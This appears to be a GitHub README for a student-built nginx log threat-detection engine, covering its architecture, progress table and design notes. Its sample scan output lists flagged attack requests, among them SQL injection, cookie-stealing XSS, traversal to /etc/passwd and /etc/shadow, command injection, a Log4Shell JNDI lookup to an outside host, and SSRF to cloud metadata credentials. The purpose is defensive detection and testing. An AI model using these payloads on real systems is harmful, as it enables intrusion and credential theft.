<div align="center">

<img src=".github/banner.svg" width="100%" alt="AI Web Threat Detection: signature and behavioural detection over nginx access logs" />

<img src="https://img.shields.io/badge/python-3.12+-0D1219?style=flat-square&logo=python&logoColor=00FF9C&labelColor=080B10" alt="Python 3.12+" />
<img src="https://img.shields.io/badge/tests-250_passing-0D1219?style=flat-square&logo=pytest&logoColor=00FF9C&labelColor=080B10" alt="250 tests passing" />
<img src="https://img.shields.io/badge/state-Redis-0D1219?style=flat-square&logo=redis&logoColor=00D9FF&labelColor=080B10" alt="Redis" />
<img src="https://img.shields.io/badge/status-step_6_of_16-0D1219?style=flat-square&labelColor=080B10" alt="Status: step 6 of 16" />

[Architecture](#architecture) · [Progress](#progress) · [Try it](#try-it) · [Design highlights](#design-highlights-so-far) · [Layout](#layout)

</div>

## Overview

A real-time threat detection engine that reads nginx access logs and decides, request by request, whether the traffic is an attack. It combines **signature rules**, which work from day 0, with an **ML ensemble** (autoencoder, random forest and isolation forest) that will learn what normal traffic looks like.

I'm building it **from scratch, step by step**, to learn how ML-based intrusion detection works end to end: log parsing, feature engineering, anomaly detection, async pipelines and real-time alerting.

> **Status:** steps 0–5 are built and tested: parser, rule engine, per-request features, per-IP behaviour, the encoder that turns them into the model's 61-number input, and a ~150,000-row labelled dataset built by replaying simulated traffic through that same pipeline. The ML ensemble, API and dashboard below are **planned**, not implemented yet.

## Architecture

```mermaid
flowchart LR
    LOG["nginx access.log"] --> PARSE["Parser"]
    PARSE --> REQ["Per-request features<br/>29 per request"]
    PARSE --> IPW["Per-IP behaviour<br/>Redis sliding windows"]
    REQ --> RULES["Rule engine<br/>signatures + behaviour"]
    IPW --> RULES
    REQ --> ENC["Encoder<br/>61-number vector<br/>+ schema fingerprint"]
    IPW --> ENC
    SIM["Training data<br/>simulated sessions,<br/>replayed through the pipeline"] -.-> ML
    ENC --> ML["ML ensemble<br/>autoencoder + random forest<br/>+ isolation forest"]
    RULES --> FUSE["Score fusion<br/>LOW / MEDIUM / HIGH"]
    ML --> FUSE
    FUSE --> DB[("PostgreSQL")]
    FUSE --> PUB["Redis pub/sub"] --> WS["WebSocket"] --> UI["Dashboard"]

    classDef done fill:#0B2A1F,stroke:#00FF9C,color:#E6EDF3
    classDef wip fill:#0B2230,stroke:#00D9FF,color:#E6EDF3
    classDef todo fill:#161B22,stroke:#3A4350,color:#8B949E
    class LOG,PARSE,REQ,IPW,RULES,ENC,SIM done
    class ML,FUSE,DB,PUB,WS,UI todo
```
<sub>Green border: built · grey: planned. Interactive map of the code: [GitDiagram](https://gitdiagram.com/Niranjan20061907/ai-threat-detection)</sub>

## Progress

| Step | What | Status |
|---|---|---|
| 0 | Project setup + hand-labelled sample log (34 lines) | ✅ |
| 1 | nginx log parser (never crashes on hostile input) | ✅ |
| 2 | Rule engine: SQLi, XSS, traversal, command injection, Log4Shell, SSRF, CRLF, open redirect, scanners | ✅ |
| 3 | Per-request features: 29 measurements per request (entropy, encoding depth, structure, client) | ✅ |
| 4 | Per-IP behaviour: 13 sliding-window features in Redis + behaviour rules (brute force, error storms, floods) | ✅ |
| 5 | Feature encoding: 42 named features → 61 numbers (one-hot, sin/cos time, log scaling) with a layout fingerprint | ✅ |
| 6 | Training data: simulated sessions (people, APIs, crawlers, 8 attack types) replayed through the real pipeline; train/test use different payloads | ✅ |
| 7 | Train the models: random forest, isolation forest, autoencoder | ⏳ |
| 8–9 | ONNX export, score fusion | |
| 10–11 | Async 4-stage pipeline, log tailer with rotation handling | |
| 12–14 | Postgres + FastAPI, WebSocket live alerts, dashboard | |
| 15–16 | Docker Compose, attack simulator, retraining loop | |

## Try it

```bash
cd backend
python3 -m venv .venv
.venv/bin/pip install -e . --group dev

.venv/bin/pytest -v                                              # 250 tests
.venv/bin/python -m app scan ../data/sample-logs/sample-access.log
.venv/bin/python -m app features ../data/sample-logs/sample-access.log --line 15
.venv/bin/python -m ml.build_dataset                             # ~35 s → data/generated/
```

Output of `scan` on the bundled sample log:

```text
LINE  SEV    SCORE  RULES                                              IP              REQUEST
  11  HIGH    0.85  SQL_INJECTION                                      192.0.2.77      GET /products?id=1'%20OR%201=1--
  12  HIGH    0.85  SQL_INJECTION                                      192.0.2.77      GET /products?id=-1%20UNION%20SELECT%20username,password%20FROM%20u...
  13  HIGH    0.80  XSS                                                192.0.2.77      GET /search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E
  14  MEDIUM  0.60  PATH_TRAVERSAL                                     192.0.2.77      GET /download?file=../../../../etc/passwd
  15  HIGH    0.70  PATH_TRAVERSAL,DOUBLE_ENCODING,HIGH_ERROR_RATE     192.0.2.77      GET /download?file=%252e%252e%252f%252e%252e%252fetc%252fshadow
  16  HIGH    0.95  COMMAND_INJECTION,PATH_TRAVERSAL                   192.0.2.77      GET /tools/ping?host=127.0.0.1;cat%20/etc/passwd
  17  HIGH    0.95  LOG4SHELL                                          198.51.100.66   GET /
  18  HIGH    0.95  LOG4SHELL                                          198.51.100.66   GET /?x=$%7Bjndi:ldap://198.51.100.66:1389/a%7D
  19  HIGH    0.70  SSRF                                               192.0.2.77      GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security...
  20  MEDIUM  0.65  CRLF_INJECTION                                     192.0.2.77      GET /redirect?url=/home%0d%0aSet-Cookie:%20session=attacker
  21  MEDIUM  0.55  OPEN_REDIRECT                                      192.0.2.77      GET /redirect?next=//evil.example.net/login
  22  LOW     0.35  SCANNER_UA                                         45.33.32.156    GET /.env
  23  LOW     0.35  SCANNER_UA                                         45.33.32.156    GET /.git/config
  24  LOW     0.35  SCANNER_UA                                         45.33.32.156    GET /wp-admin/
  25  LOW     0.35  SCANNER_UA                                         45.33.32.156    GET /phpmyadmin/
  26  LOW     0.40  SCANNER_UA,HIGH_ERROR_RATE                         45.33.32.156    GET /admin.php
  29  MEDIUM  0.60  BRUTE_FORCE                                        192.0.2.140     POST /login
  30  MEDIUM  0.60  BRUTE_FORCE                                        192.0.2.140     POST /login
  31  HIGH    0.90  LOGIN_AFTER_FAILURES,BRUTE_FORCE,HIGH_ERROR_RATE   192.0.2.140     POST /login

34 lines | 32 parsed | 2 malformed | flagged: HIGH 9, MEDIUM 5, LOW 5
```

On the labelled sample: every attack is caught with zero false positives on normal traffic. Brute force is caught from the third failed login, and the successful login that follows is HIGH. The first two failures can't be flagged in real time: at that point they look exactly like a user mistyping a password.

## Design highlights so far

- **Tests first.** A hand-labelled log (`data/sample-logs/labels.csv`) is the ground truth every detector is scored against.
- **The parser never raises.** Logs contain attacker-controlled bytes, so bad lines return `None` instead of crashing a 24/7 pipeline.
- **Measured before optimising.** A split-based "fast path" was benchmarked at only ~10% faster than the regex (`strptime` takes ~90% of parse time), so it was removed.
- **Decode before matching.** Repeated URL-decoding defeats double-encoding evasion (`%252e%252e%252f` → `../`).
- **Rules are data.** Each rule declares its regex, severity score and which fields it searches (Log4Shell is checked in the User-Agent and Referer too).
- **Score = max + small boost.** Several weak signals can't outrank one critical one.
- **False-positive tests for every rule.** `rock and roll`, `o'reilly`, `;jsessionid`, curl and Googlebot must stay clean.
- **Features are a typed, frozen dataclass**, not a loose dict. A typo in a feature name is an error, and the field order defines the model's input order.
- **Decode depth as a feature.** How many layers of URL encoding a request uses (`%252e` = 2) is a strong evasion signal; normal traffic is almost always 0.
- **Behaviour in Redis sorted sets.** One sorted set per IP (score = timestamp) makes every sliding window a single range query; five commands run in one atomic round trip, keys expire when an IP goes quiet, and history per IP is capped so a flood can't exhaust memory.
- **Storage behind an interface.** The same contract tests run against an in-memory store and Redis, so the CLI needs no server and the service can share state across workers.
- **Minimum sample sizes for ratios.** One 404 is a 100% error rate; behaviour rules only judge a ratio after enough requests.
- **The encoder is a contract.** Models read positions, not names, so every feature is either encoded or excluded with a written reason (a test enforces it), and a SHA-256 fingerprint of the layout will stop a model from running on a vector it wasn't trained on.
- **Encodings that don't lie to the model.** Categories are one-hot with an `other` bucket (GET=1, POST=2 would invent an order), file extensions are grouped by risk, hour and weekday are sin/cos so 23:00 sits next to 00:00, and attacker-controlled sizes and counts are log-scaled. Learned scaling waits for training so test data can't leak into it.
- **Training data from behaviour, not from vectors.** The generator simulates sessions (a person reading pages, an app polling an API, a crawler, a health check, scanners, brute force, injection attempts) and writes real log lines. Those are replayed through the production parser, features, window aggregator and encoder, so training features can't drift from live ones and the per-IP behaviour columns hold real values.
- **A test set that measures generalisation.** Train and test use disjoint attack payloads and separate simulations, and the test pool includes evasions the rules miss (SQL comments, HTML entities, the metadata IP written as `2852039166`). Hard negatives (quotes in searches, random tracking tokens, shared office IPs, insiders on internal IPs) stop the models learning shortcuts.
- **Precise definitions over library shortcuts.** Python's `is_private` treats documentation ranges like `192.0.2.0/24` as private, and `splitext('/.env')` returns no extension. Both would hide real signals, so both are defined explicitly and tested.

## Layout

```
backend/
  app/
    core/ingestion/parsers.py    nginx combined-format parser
    core/features/patterns.py    attack regexes + URL decoding
    core/features/signatures.py  scanner and crawler User-Agents
    core/features/extractor.py   29 per-request features
    core/features/stats.py       Shannon entropy
    core/features/window.py      13 per-IP sliding-window features
    core/features/event_store.py in-memory and Redis history stores
    core/features/aggregator.py  ties store + window maths together
    core/features/encoder.py     features -> 61-number model input
    core/detection/rules.py      signature + behaviour rules
    core/detection/severity.py   LOW / MEDIUM / HIGH
    __main__.py                  CLI: `scan` and `features` commands
  ml/
    payloads.py                  attack payloads, split train / test
    traffic.py                   session simulator -> labelled access logs
    build_dataset.py             replays logs -> X.npy, y.npy, meta.json
  tests/
data/sample-logs/                hand-labelled sample traffic
```

---

<div align="center"><sub><code>01 // SECURITY ENGINEERING</code> · part of <a href="https://github.com/Niranjan20061907">Niranjan K's portfolio</a></sub></div>
